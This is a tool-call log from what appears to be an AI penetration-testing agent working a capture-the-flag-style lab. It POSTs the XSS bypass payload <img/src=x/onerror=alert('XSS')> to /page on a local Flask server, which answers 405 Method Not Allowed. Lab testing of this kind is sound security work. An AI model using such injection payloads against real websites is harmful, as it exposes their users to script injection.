# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Identifier**: xss_bypass_post_and_events
- **Call ID**: 3EOUdca349Xy5JXOJBOlJ6RKnb4

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32811
body: name=<img/src=x/onerror=alert('XSS')>
concurrent: 5
content-type: application/x-www-form-urlencoded
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 4096
method: POST
paths: /page
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/1] /page -> Status: 405, Size: 178 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1379502680.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page
Status: 405
Size: 178 bytes
HTTPS: false
Response:
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 10:06:37 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page                                              405      178       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
